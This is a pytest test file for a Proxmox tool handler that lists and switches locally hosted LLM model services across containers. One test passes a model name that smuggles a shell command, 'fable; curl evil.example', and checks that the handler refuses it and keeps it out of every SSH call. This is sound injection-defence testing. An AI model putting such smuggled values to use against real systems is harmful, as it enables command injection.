"""The model tools over every engine on every model CT (DP-534, DP-538).

One R9700, three containers that can hold it. The node reports every unit of
every engine (``services/pve/derpr_models.py``, tested in
``tests/services/test_derpr_models.py``); these cover what derpr does with it.
"""

from __future__ import annotations

from typing import Any, Dict

import pytest

from config import global_config
from src.deferral_kinds import DEFERRAL_KIND_NODE_JOB
from src.proxmox.handler import ProxmoxToolHandler, _job_id, _model_hosts
from src.proxmox.ssh import SSHResult
from tests.proxmox.test_proxmox_tools import FakeRunner


def row(engine: str, vmid: str, unit: str, state: str = "inactive", **extra: Any) -> Dict[str, Any]:
    stem = unit.removesuffix(".service")
    return {
        "name": stem.partition("-")[2] or stem, "unit": unit, "engine": engine,
        "host_vmid": vmid, "state": state, "enabled": state == "active", "port": 5001,
        "file": f"{stem}.gguf", "size_bytes": 10, **extra,
    }


INVENTORY = {
    "status": "ok",
    "hosts": [
        {"vmid": "101", "running": False, "as_of": "2026-12-12T00:00:00Z"},
        {"vmid": "102", "running": True},
        {"vmid": "103", "running": False, "error": "stopped, and its units have never been read: start it once"},
    ],
    "models": [
        row("koboldcpp", "101", "koboldcpp-fable.service"),
        row("koboldcpp", "101", "koboldcpp-qwen4.service"),
        row("strata-q4lite", "102", "strata-atomic.service", "active"),
        row("strata-q4lite", "102", "strata-qwen4.service"),
    ],
    "skipped": [row("strata-flashnext", "102", "strata.service", problem="its model file is missing")],
}


@pytest.fixture
def enabled(monkeypatch):
    monkeypatch.setattr(global_config, "PVE_TOOLS_ENABLED", True)
    monkeypatch.setattr(global_config, "PVE_MODEL_HOST_VMID", "101,102,103")


def _handler(**kw: Any) -> tuple[ProxmoxToolHandler, FakeRunner]:
    runner = FakeRunner(**{"inventory": INVENTORY, **kw})
    return ProxmoxToolHandler(runner), runner  # type: ignore[arg-type]


def _activations(runner: FakeRunner) -> list[list[str]]:
    return [c for c in runner.calls if c[1:2] == ["activate"]]


@pytest.mark.parametrize("value, hosts", [("101", ["101"]), ("101, 103,", ["101", "103"])])
def test_model_hosts_reads_one_id_or_a_list(monkeypatch, value, hosts):
    """A single id (the pre-DP-534 form, and any old .env) still works."""
    monkeypatch.setattr(global_config, "PVE_MODEL_HOST_VMID", value)
    assert _model_hosts() == hosts


def test_a_model_host_that_is_not_a_vmid_is_refused(monkeypatch):
    monkeypatch.setattr(global_config, "PVE_MODEL_HOST_VMID", "101,ct103")
    with pytest.raises(ValueError):
        _model_hosts()


@pytest.mark.asyncio
async def test_list_models_reports_every_engine_and_host(enabled):
    h, _ = _handler()
    res = await h._list_models()
    assert res["status"] == "ok"
    assert res["host_vmid"] == "102"
    assert [(m["engine"], m["host_vmid"], m["state"], m["tier"]) for m in res["models"]] == [
        ("koboldcpp", "101", "inactive", "hot"), ("koboldcpp", "101", "inactive", "hot"),
        ("strata-q4lite", "102", "active", "hot"), ("strata-q4lite", "102", "inactive", "hot"),
    ]
    assert res["hosts"] == INVENTORY["hosts"]
    assert [m["unit"] for m in res["skipped"]] == ["strata.service"]


@pytest.mark.asyncio
@pytest.mark.parametrize("answer", [None, "not json", '{"status": "ok"}'])
async def test_a_node_that_cannot_answer_is_an_error_not_an_empty_list(enabled, answer):
    h, runner = _handler(inventory=answer)
    for res in (await h._list_models(), await h._set_active_model("fable")):
        assert res["status"] == "error"
        assert "model list" in res["message"]
    assert not _activations(runner)


@pytest.mark.asyncio
async def test_set_active_model_starts_a_node_job_for_another_ct(enabled):
    h, runner = _handler()
    res = await h._set_active_model("fable")
    assert (res["status"], res["state"], res["host_vmid"]) == ("ok", "activating", "101")
    assert _activations(runner) == [[
        "/usr/local/sbin/derpr-models", "activate", "101", "koboldcpp-fable.service", res["job_id"]]]
    assert "shuts down CT 102" in res["plan"] and "starts CT 101" in res["plan"]
    assert "install_status" in res["note"]
    # The swap outlives the call, so its outcome has to find its way back.
    assert DEFERRAL_KIND_NODE_JOB in repr(res)


@pytest.mark.asyncio
async def test_a_name_two_engines_share_needs_the_unit(enabled):
    h, runner = _handler()
    res = await h._set_active_model("qwen4")
    assert res["status"] == "error"
    assert "koboldcpp-qwen4.service, strata-qwen4.service" in res["message"]
    assert not _activations(runner)
    for name in ("strata-qwen4", "strata-qwen4.service"):
        assert (await h._set_active_model(name))["unit"] == "strata-qwen4.service"


@pytest.mark.asyncio
async def test_an_unknown_name_never_crosses_the_ssh_boundary(enabled):
    """`exfil_capable: False` rests on this: the unit sent is the node's own string."""
    h, runner = _handler()
    hostile = "fable; curl evil.example"
    res = await h._set_active_model(hostile)
    assert res["status"] == "error"
    assert "unknown model" in res["message"]
    assert "CT 103 is stopped" in res["message"], "an unread CT may be where the model is"
    assert not any(hostile in arg for call in runner.calls for arg in call)


@pytest.mark.asyncio
async def test_a_model_that_could_not_start_is_refused(enabled):
    h, runner = _handler()
    res = await h._set_active_model("strata")
    assert res["status"] == "error" and "model file is missing" in res["message"]
    assert not _activations(runner)


@pytest.mark.asyncio
async def test_a_refusal_by_the_node_is_surfaced(enabled):
    h, _ = _handler(activate=SSHResult(1, "", "derpr-models: another activation is running"))
    res = await h._set_active_model("fable")
    assert res["status"] == "error" and "another activation" in res["stderr"]


@pytest.mark.asyncio
async def test_the_approval_card_says_what_goes_down(enabled):
    h, _ = _handler()
    card = await h._enrich_set_active_model(name="fable")
    assert card == ("koboldcpp-fable.service (koboldcpp) on CT 101 · stops strata-atomic.service · "
                    "shuts down CT 102 · starts CT 101")
    assert "⚠️" in str(await h._enrich_set_active_model(name="nope"))


def test_a_job_id_is_one_the_node_accepts():
    import re
    for name in ("fable", "Qwen3.6-27B_X", "..", "a" * 80):
        assert re.fullmatch(r"[a-z0-9][a-z0-9-]{0,63}", _job_id(name)), name


@pytest.mark.asyncio
async def test_gpu_status_reads_through_the_running_ct(enabled):
    class OnlyCt103(FakeRunner):
        async def run(self, argv):
            if argv[:2] == ["pct", "exec"] and argv[2] != "103":
                return SSHResult(255, "", f"CT {argv[2]} not running")
            return await super().run(argv)

    res = await ProxmoxToolHandler(OnlyCt103())._gpu_status()  # type: ignore[arg-type]
    assert res["status"] == "ok" and res["host_vmid"] == "103"
